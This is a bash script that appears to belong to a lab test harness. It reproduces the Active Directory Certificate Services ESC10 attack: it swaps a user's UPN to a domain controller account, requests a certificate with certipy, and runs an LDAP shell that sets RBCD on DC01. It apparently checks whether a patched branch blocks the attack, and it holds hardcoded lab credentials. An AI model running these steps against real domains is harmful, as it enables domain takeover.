#!/usr/bin/env bash
# Item 72b, case 2 redo: ESC10 Schannel path. The first attempt issued an
# alice-UPN certificate because the UPN swap had not applied; this version
# verifies the issued SAN UPN before using the certificate.
set -uo pipefail
BR="${BR:-patched-2762}"
. "$(dirname "$0")/lib.sh"
OUT="$EVID/72b2-$BR"; mkdir -p "$OUT"; cd "$LAB"
guard_branch "$BR"
r3_push_ps
push "$DC01_NAME" r3/ps/r3-22-dc-upn.ps1
: > "$OUT/run.log"
upn() { local a="$1" t="$2" u="${3:-administrator@lab.local}"; gc "$DC01_NAME" 120000 -Command "& 'C:\lab\r3-22-dc-upn.ps1' -Action '$a' -User alice -Upn '$u' -Tag '$t'" | tail -4; pull "$DC01_NAME" "C:\\lab\\export\\r3-upn-$t.txt" "$OUT/upn-$t.txt"; }
req_alice() { local out="$1"; kali "rm -f $out.pfx $out.pem $out.der; timeout 180 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template User -out $out > $out-req.txt 2>&1; echo RC=\$? >> $out-req.txt"; }
wait_warm() { local d=$(( $(date +%s) + 2400 )) i=0
  while [ "$(date +%s)" -lt "$d" ]; do i=$((i+1))
    kali "rm -f wtest.pfx; timeout 120 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template User -out wtest > wtest-req.txt 2>&1; echo RC=\$? >> wtest-req.txt"
    kali "grep -q 'Successfully requested certificate' wtest-req.txt" >/dev/null 2>&1 && { log "CA warm at $i"; return 0; }
    log "CA cold at $i"; sleep 60; done; return 1; }

wait_warm || log "warm wait failed"
log "set alice UPN to DC01\$@lab.local and verify"
upn set 72b2-c2 'DC01$@lab.local' | tee -a "$OUT/run.log"
grep -aE 'upn_after' "$OUT/upn-72b2-c2.txt" | tee -a "$OUT/run.log"

ok=0
for i in 1 2 3; do
    req_alice esc10c2
    if ! kali "grep -q 'Successfully requested certificate' esc10c2-req.txt" >/dev/null 2>&1; then
        log "  request failed, retry"; sleep 75; continue
    fi
    cert_inspect esc10c2
    san=$(kali_raw "openssl x509 -in /tmp/r3/$BR/esc10c2.pem -noout -text 2>/dev/null | grep -A2 'Subject Alternative Name' | grep -o 'UPN:[^,]*' | head -1")
    log "  issued SAN: $san"
    case "$san" in
        *'DC01$@lab.local'*) ok=1; break ;;
        *) log "  SAN is not DC01\$, re-issuing while the swap is still set"; sleep 20 ;;
    esac
done
upn restore 72b2-c2r | tee -a "$OUT/run.log"
if [ "$ok" != "1" ]; then log "case 2 could not be issued with the DC01\$ UPN"; fi

for cmm in 0x1F 0x18; do
    set_dc 2 "$cmm" "72b2-$cmm" | tail -4 | tee -a "$OUT/run.log"
    kali "printf 'whoami\\nset_rbcd DC01\$\\nexit\\n' | timeout 150 certipy auth -pfx esc10c2.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > ldap-esc10c2-$cmm.txt 2>&1; echo RC=\$? >> ldap-esc10c2-$cmm.txt"
    log "  CMM $cmm: $(kali "grep -aE 'u:LAB|Authenticated|Failed|RBCD|error' ldap-esc10c2-$cmm.txt | head -3 | tr '\n' ' '")"
done
set_dc 2 0x18 72b2-restore >/dev/null 2>&1
pull_kali_dir "/tmp/r3/$BR" "$OUT/kali"
{
  echo "item72b2 ESC10 case 2, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  echo "--- UPN ---"; grep -aE 'upn_' "$OUT"/upn-72b2-*.txt 2>/dev/null
  echo "--- issued SAN ---"; openssl x509 -in "$OUT/kali/esc10c2.pem" -noout -subject -ext subjectAltName 2>/dev/null
  echo "--- carriers ---"; cat "$OUT/kali/esc10c2-carrier.txt" 2>/dev/null
  for c in 0x1F 0x18; do echo "--- CMM $c ---"; grep -aE 'after_scbe|after_cmm' "$OUT/state-dc-72b2-$c.txt" 2>/dev/null; grep -aE 'u:LAB|Authenticated|Failed|RBCD|error|RC=' "$OUT/kali/ldap-esc10c2-$c.txt" 2>/dev/null | head -6; done
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM72B2_DONE"
